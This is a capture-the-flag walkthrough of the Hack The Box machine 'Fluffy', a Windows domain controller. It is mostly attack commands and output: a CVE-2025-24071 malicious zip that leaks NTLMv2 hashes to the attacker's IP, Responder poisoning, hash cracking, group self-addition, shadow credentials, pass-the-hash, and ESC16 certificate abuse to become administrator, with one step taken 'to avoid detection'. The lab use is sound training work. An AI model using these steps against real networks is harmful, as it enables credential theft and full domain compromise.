# <div align="center">[Fluffy - HackTheBox writeup](https://app.hackthebox.com/machines/Fluffy)</div>

<div align="center">An easy Windows Active Directory machine where pre-discovered credentials lead to an NTLMv2 hash capture via CVE-2025-24071, then privilege escalation through shadow credentials and an ESC16 certificate authority abuse to full domain compromise.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Windows" src="https://img.shields.io/badge/OS-Windows-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Fluffy" width="500" /></p>

## Introduction

[Fluffy](https://app.hackthebox.com/machines/Fluffy) is an easy-rated Windows machine on Hack The Box designed to simulate real-world penetration testing. The engagement starts with pre-discovered credentials:

```
Username: j.fleischman
Password: J0elTHEM4n1990!
```

Using these credentials for initial access, enumeration reveals a vulnerability (**CVE-2025-24071**) that allows capturing the NTLMv2 hash. Leveraging this flaw, we escalate privileges and gain full system compromise.

## Initial Reconnaissance

We begin with an **Nmap scan** to enumerate open ports and services:

```
nmap -sV -sC -Pn 10.10.11.69
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-08-30 18:01:46Z)
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-08-30T18:03:09+00:00; +6h34m50s from scanner time.
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Not valid before: 2025-04-17T16:04:17
|_Not valid after:  2026-04-17T16:04:17
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Not valid before: 2025-04-17T16:04:17
|_Not valid after:  2026-04-17T16:04:17
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-08-30T18:03:09+00:00; +6h34m50s from scanner time.
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Not valid before: 2025-04-17T16:04:17
|_Not valid after:  2026-04-17T16:04:17
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: fluffy.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-08-30T18:03:10+00:00; +6h34m49s from scanner time.
| ssl-cert: Subject: commonName=DC01.fluffy.htb
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.fluffy.htb
| Not valid before: 2025-04-17T16:04:17
|_Not valid after:  2026-04-17T16:04:17
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2025-08-30T18:02:30
|_  start_date: N/A
|_clock-skew: mean: 6h34m49s, deviation: 0s, median: 6h34m48s
```

**Scan Results:**

- **53/tcp** -> DNS (Simple DNS Plus)
- **88/tcp** -> Kerberos
- **139/tcp** -> NetBIOS-SSN
- **389/tcp & 636/tcp & 3268/tcp & 3269/tcp** -> LDAP / LDAPS (Active Directory)
- **445/tcp** -> SMB
- **464/tcp** -> Kerberos kpasswd
- **593/tcp** -> RPC over HTTP
- **5985/tcp** -> WinRM (HTTP)

The results confirm this is a **Windows Domain Controller** (`DC01.fluffy.htb`) running Active Directory services.

From the LDAP certificate and Nmap output, we identify the **domain name**: `fluffy.htb` and the **DC hostname**: `dc01.fluffy.htb`

To ensure proper name resolution during the engagement, we add them to our `/etc/hosts` file:

```
echo "10.10.11.69   fluffy.htb dc01.fluffy.htb" | sudo tee -a /etc/hosts
```

## Post-Enumeration (SMB Access & File Discovery)

With valid credentials in hand, the next step is to enumerate accessible SMB shares. Using **smbmap**, we authenticate as `j.fleischman` with the given password.

```
$ smbmap -H 10.10.11.69 -u 'j.fleischman' -p 'J0elTHEM4n1990!'

[+] IP: 10.10.11.69:445 Name: fluffy.htb           Status: Authenticated
 Disk                                                   Permissions Comment
 ----                                                   ----------- -------
 ADMIN$                                             NO ACCESS Remote Admin
 C$                                                 NO ACCESS Default share
 IPC$                                               READ ONLY Remote IPC
 IT                                                 READ, WRITE
 NETLOGON                                           READ ONLY Logon server share
 SYSVOL                                             READ ONLY Logon server share
[*] Closed 1 connections
```

**Results:**

- `IPC$` -> Read-only
- `NETLOGON` -> Read-only
- `SYSVOL` -> Read-only
- `IT` -> **Read/Write access**
- `ADMIN$` & `C$` -> No Access

The **IT share** looks interesting since we have **both read and write permissions**, which is often a useful foothold in AD environments.

## Connecting to the IT Share

We connect to the share with **smbclient**:

```
smbclient //10.10.11.69/IT -U j.fleischman
Password: J0elTHEM4n1990!
```

Once inside, we list the available files:

```
smb: \> ls
  .                                   D        0  Sat Aug 30 23:49:38 2025
  ..                                  D        0  Sat Aug 30 23:49:38 2025
  Everything-1.4.1.1026.x64           D        0  Fri Apr 18 20:38:44 2025
  Everything-1.4.1.1026.x64.zip       A  1827464  Fri Apr 18 20:34:05 2025
  KeePass-2.58                        D        0  Fri Apr 18 20:38:38 2025
  KeePass-2.58.zip                    A  3225346  Fri Apr 18 20:33:17 2025
  Upgrade_Notice.pdf                  A   169963  Sat May 17 20:01:07 2025

5842943 blocks of size 4096. 2223323 blocks available
smb: \>
```

Here, we notice two installer packages (`Everything` and `KeePass`) and a PDF document named **Upgrade_Notice.pdf**. PDFs in AD environments often contain upgrade guides, IT memos, or even sensitive operational details making it worth inspecting.

## Downloading the PDF

We grab the file locally:

```
smb: \> get Upgrade_Notice.pdf
```

## Exploitation: Leveraging CVE-2025-24071

After reviewing `Upgrade_Notice.pdf`, I noticed references to **recent CVEs affecting file handling in Windows**, particularly **CVE-2025-24071**, which allows **NTLMv2 hash leakage via RAR/ZIP extraction and** `**.library-ms**` **files**.

<p align="center"><img src="images/02-cve-reference.png" alt="CVE reference in Upgrade_Notice.pdf" /></p>

Since the IT share was **writable**, it became an ideal place to upload **malicious files** to exploit this vulnerability. I decided to use a public proof-of-concept by 0x6rss to generate the payload.

First, I cloned the repository and navigated to the PoC directory:

```
git clone https://github.com/0x6rss/CVE-2025-24071_PoC
cd CVE-2025-24071_PoC/
```

The repository includes a Python script (`poc.py`) to generate a malicious `.zip` file:

```
$ python3 poc.py
Enter your file name: Testing
Enter IP (EX: 192.168.1.162): 10.10.14.55
completed
```

The script prompted me for:

- **File name**: I chose `Testing`
- **IP address**: I entered my VPN IP

After a few seconds, the script completed and generated `exploit.zip`. To make transferring it to the target easier, I moved the file to my home directory:

```
mv exploit.zip ~/
```

This prepared the payload for upload to the **writable IT share** on the target machine.

## Preparing to Capture NTLMv2 Hashes

Before uploading the exploit, I needed a way to **catch the NTLMv2 hashes** that would be leaked when the vulnerable process interacted with the malicious file. For this, I used **Responder**, a popular tool for capturing hashes on Windows networks.

I cloned and set up Responder as follows:

```
git clone https://github.com/lgandx/Responder
cd Responder/
python3 -m venv .
source bin/activate
python3 -m pip install netifaces
sudo $(which python3) Responder.py -I tun0 -wvF
```

With Responder running, I was ready to **capture any NTLMv2 authentication attempts** triggered by the exploit.

```
(Responder) death@esther:~/Responder$ sudo $(which python3) Responder.py -I tun0 -wvF
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[+] Poisoners:
    LLMNR                      [ON]
    NBT-NS                     [ON]
    MDNS                       [ON]
    DNS                        [ON]
    DHCP                       [OFF]

[+] Servers:
    HTTP server                [ON]
    HTTPS server               [ON]
    WPAD proxy                 [ON]
    Auth proxy                 [OFF]
    SMB server                 [ON]
    Kerberos server            [ON]
    SQL server                 [ON]
    FTP server                 [ON]
    IMAP server                [ON]
    POP3 server                [ON]
    SMTP server                [ON]
    DNS server                 [ON]
    LDAP server                [ON]
    MQTT server                [ON]
    RDP server                 [ON]
    DCE-RPC server             [ON]
    WinRM server               [ON]
    SNMP server                [ON]

[+] HTTP Options:
    Always serving EXE         [OFF]
    Serving EXE                [OFF]
    Serving HTML               [OFF]
    Upstream Proxy             [OFF]

[+] Poisoning Options:
    Analyze Mode               [OFF]
    Force WPAD auth            [ON]
    Force Basic Auth           [OFF]
    Force LM downgrade         [OFF]
    Force ESS downgrade        [OFF]

[+] Generic Options:
    Responder NIC              [tun0]
    Responder IP               [10.10.14.55]
    Responder IPv6             [dead:beef:2::1035]
    Challenge set              [random]
    Don't Respond To Names     ['ISATAP', 'ISATAP.LOCAL']
    Don't Respond To MDNS TLD  ['_DOSVC']
    TTL for poisoned response  [default]

[+] Current Session Variables:
    Responder Machine Name     [WIN-08P8PUGURAD]
    Responder Domain Name      [7KCU.LOCAL]
    Responder DCE-RPC Port     [49507]

[*] Version: Responder 3.1.7.0
[*] Author: Laurent Gaffie, <lgaffie@secorizon.com>
[*] To sponsor Responder: https://paypal.me/PythonResponder

[+] Listening for events...
```

## Uploading the Exploit to the IT Share

With `exploit.zip` ready and Responder active, I connected to the IT share using **smbclient**:

```
smbclient //10.10.11.69/IT -U j.fleischman
Password: J0elTHEM4n1990!
```

Once connected, I uploaded the malicious file:

```
smb: \> put ~/exploit.zip
```

After uploading the file twice, Responder successfully captured the NTLMv2 hash.

<p align="center"><img src="images/03-responder-hash.png" alt="Responder captures the NTLMv2 hash" /></p>

## Cracking the NTLMv2 Hash

With the NTLMv2 hash captured via Responder, the next step was to **crack it locally** using **Hashcat**. I used the `-m 5600` mode, which is specifically for NTLMv2 hashes, and supplied the popular `rockyou.txt` wordlist:

```
hashcat -m 5600 hash.txt ~/wordlists/rockyou.txt
```

After some time, Hashcat successfully cracked the hash, revealing the credentials:

```
P.AGILA::FLUFFY:6545deba8715af74:b7e35c79094fb8cdb0dbf594bf98af41:010100...:prometheusx-303
```

The **username** was `p.agila` and the **password** was `prometheusx-303`.

## Verifying the Cracked Credentials

To confirm that the credentials worked, I used **smbmap** to authenticate against the target's SMB shares:

```
smbmap -H 10.10.11.69 -u 'p.agila' -p 'prometheusx-303'
```

The output showed a successful authentication:

```
[+] IP: 10.10.11.69:445	Name: fluffy.htb          	Status: Authenticated
	Disk       Permissions    Comment
	----       -----------   -------
	ADMIN$     NO ACCESS     Remote Admin
	C$         NO ACCESS     Default share
	IPC$       READ ONLY     Remote IPC
	IT         READ, WRITE
	NETLOGON   READ ONLY     Logon server share
	SYSVOL     READ ONLY     Logon server share
```

The `IT` share still had **read and write access**, confirming that the new credentials were valid.

## Active Directory Enumeration with BloodHound

With valid credentials (`p.agila:prometheusx-303`), I used **BloodHound.py** to map the Active Directory environment and identify potential privilege escalation paths. BloodHound provides a **graphical and queryable view of AD relationships**, making it easier to spot users, groups, and computers with sensitive permissions.

I ran the following command to enumerate everything and generate a zip output:

```
python3 bloodhound -u 'p.agila' -p 'prometheusx-303' -d 'fluffy.htb' -ns '10.10.11.69' -c 'All' --zip
```

The results included:

- **1 domain**: fluffy.htb
- **10 users**, **54 groups**, **2 GPOs**, **1 OU**, and **19 containers**
- Computers, including **DC01.fluffy.htb**
- AD relationships highlighting **privileged groups and service accounts**

Note: Kerberos TGT retrieval failed due to clock skew, so BloodHound fell back to **NTLM authentication**.

## Identifying Privileged Groups

Analysis revealed that `**p.agila**` **can add itself to the** `**SERVICE ACCOUNTS**` **group**. This is significant because **members of SERVICE ACCOUNTS have write permissions** over other service accounts like `CA_SVC` and `LDAP_SVC`.

Being able to modify these accounts allows leveraging **KeyCredential/Shadow Certificate attacks**, which can be exploited for **privilege escalation to domain administrator or other sensitive accounts**.

## Adding p.agila to SERVICE ACCOUNTS

I used **BloodyAD** to add `p.agila` to the `SERVICE ACCOUNTS` group:

```
bloodyAD --host '10.10.11.69' -d 'dc01.fluffy.htb' -u 'p.agila' -p 'prometheusx-303' add groupMember 'SERVICE ACCOUNTS' p.agila
```

Output confirmed the action:

```
[+] p.agila added to SERVICE ACCOUNTS
```

Now, `p.agila` has **GenericWrite permissions** on service accounts such as `CA_SVC` and `LDAP_SVC`.

## Privilege Escalation Using Shadow Credentials

With `p.agila` in the `SERVICE ACCOUNTS` group, I could manipulate high-privilege service accounts like `WINRM_SVC`. Using **GenericWrite permissions**, I added a **KeyCredential (shadow certificate)** to escalate privileges without a password. I leveraged **Certipy** to automatically generate and apply the shadow credential to `WINRM_SVC`:

```
certipy shadow auto -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -account 'WINRM_SVC' -dc-ip '10.10.11.69'
```

Certipy handled the process:

- Generated a certificate and KeyCredential
- Added it to the `WINRM_SVC` account
- Authenticated as `WINRM_SVC` and retrieved a **TGT**
- Extracted the NT hash for the account

This gave me full access to `WINRM_SVC` without needing its password.

## Accessing the System with Evil-WinRM

With the NT hash in hand, I connected to the target using **Evil-WinRM**, a PowerShell remote management tool:

```
evil-winrm -i 10.10.11.69 -u 'winrm_svc' -H '33bd09dcd697600edf6b3a7af4875767'
```

Once connected, I had a fully interactive **PowerShell shell** on the Windows machine:

```
*Evil-WinRM* PS C:\Users\winrm_svc\Documents>
```

## Capturing the User Flag

Navigating to the `Desktop` directory of `WINRM_SVC` revealed the **user flag**:

```
cd Desktop
ls
type user.txt
```

## Privilege Escalation via ESC16 (Certificate Authority Vulnerability)

During the assessment, I discovered that the **Certificate Authority (CA) on** `**DC01.fluffy.htb**` was vulnerable to **ESC16**, a misconfiguration that allows abusing certificate templates to escalate privileges. Although the `WINRM_SVC` account itself didn't hold elevated rights, its **access to the CA** enabled targeting a more privileged account, such as `administrator`.

I confirmed the vulnerability using **Certipy**:

```
certipy find -username ca_svc -hashes :ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.10.11.69 -vulnerable
```

Certipy enumeration revealed:

- **Certificate Authority**: `fluffy-DC01-CA` (`DC01.fluffy.htb`)
- **Web Enrollment**: Disabled for both HTTP and HTTPS
- **Permissions**:
- `ManageCa` -> Domain Admins, Enterprise Admins, Administrators
- `ManageCertificates` -> Domain Admins, Enterprise Admins, Administrators
- `Enroll` -> Cert Publishers
- **Vulnerability**: **ESC16 (Security Extension is disabled)**

```
[!] Vulnerabilities
  ESC16: Security Extension is disabled
[*] Remarks
  ESC16: Other prerequisites may be required for exploitation. See the wiki for details.
```

### Step 1: Reading the UPN of the Target Account

Using **Certipy**, I read the **UPN (User Principal Name)** of the victim account `ca_svc`:

```
faketime '2025-08-12 21:06:29' certipy account -u "p.agila@fluffy.htb" -p "prometheusx-303" -dc-ip "10.10.11.69" -user 'ca_svc' read
```

This allowed me to **confirm the account details** needed to request a certificate on its behalf.

### Step 2: Updating the Victim's UPN

I temporarily updated `ca_svc`'s UPN to match the target administrator account:

```
faketime '2025-08-12 21:06:29' certipy account -u "p.agila@fluffy.htb" -p "prometheusx-303" -dc-ip "10.10.11.69" -upn 'administrator' -user 'ca_svc' update
```

### Step 3: Requesting a Certificate for Administrator

Next, I requested a certificate from the CA using the victim account's privileges:

```
faketime '2025-08-12 21:06:29' certipy req -u "ca_svc@dc01.fluffy.htb" -hashes "ca0f4f9e9eb8a092addf53bb03fc98c8" -ca 'fluffy-DC01-CA' -template User -upn "administrator@dc01.fluffy.htb" -dc-ip "10.10.11.69"
```

This **issued a certificate** that allowed me to authenticate as the administrator.

### Step 4: Reverting the Victim Account's UPN

After obtaining the certificate, I restored the victim account's UPN to avoid detection:

```
faketime '2025-08-12 21:06:29' certipy account -u "p.agila@dc01.fluffy.htb" -p "prometheusx-303" -dc-ip "10.10.11.69" -upn 'ca_svc@dc01.fluffy.htb' -user 'ca_svc' update
```

### Step 5: Authenticating as Administrator

Finally, I used the newly obtained certificate to authenticate as `administrator`:

```
faketime '2025-08-12 21:06:29' certipy auth -dc-ip "10.10.11.69" -pfx 'administrator.pfx' -username 'administrator' -domain "fluffy.htb"
```

## Root Flag.txt

With the **administrator NTLM hash**, I spawned a shell using Evil-WinRM:

```
evil-winrm -i 10.10.11.69 -u administrator -H 8da83a3fa618b6e3a00e93f676c92a6e
```

After exploiting the **ESC16 CA vulnerability** and authenticating as `administrator`, I gained full SYSTEM-level access to the Fluffy machine via **Evil-WinRM**. Navigating to the Administrator's Desktop revealed the **root flag**:

```
cd C:\Users\Administrator\Desktop
ls
type root.txt
```

Thanks for taking the time to read my write-up! I hope you found it **informative and useful** for your own penetration testing practice.
